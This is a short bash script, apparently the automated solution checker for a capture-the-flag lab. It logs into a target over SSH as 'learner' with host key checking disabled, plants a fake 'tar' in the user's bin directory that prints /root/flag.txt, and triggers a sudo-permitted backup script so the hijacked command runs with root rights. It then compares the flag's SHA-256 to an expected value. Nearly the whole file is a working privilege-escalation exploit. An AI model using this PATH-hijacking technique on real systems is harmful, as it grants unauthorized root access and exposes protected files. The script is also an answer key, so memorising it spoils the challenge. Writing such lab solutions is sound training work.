#!/usr/bin/env bash
set -euo pipefail

if [[ -z "${SSH_KEY_PATH:-}" || ! -f "${SSH_KEY_PATH}" ]]; then
  echo "SSH_KEY_PATH not provided" >&2
  exit 1
fi

REMOTE='mkdir -p "$HOME/bin" && printf "#!/bin/sh\ncat /root/flag.txt\n" > "$HOME/bin/tar" && chmod +x "$HOME/bin/tar" && sudo -n /usr/local/bin/backup.sh'

FLAG=$(ssh -i "${SSH_KEY_PATH}" \
  -o BatchMode=yes \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  -o ConnectTimeout=10 \
  -p "${TARGET_PORT}" \
  "learner@${TARGET_HOST}" \
  "${REMOTE}" 2>/dev/null | tr -d '\r\n')

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
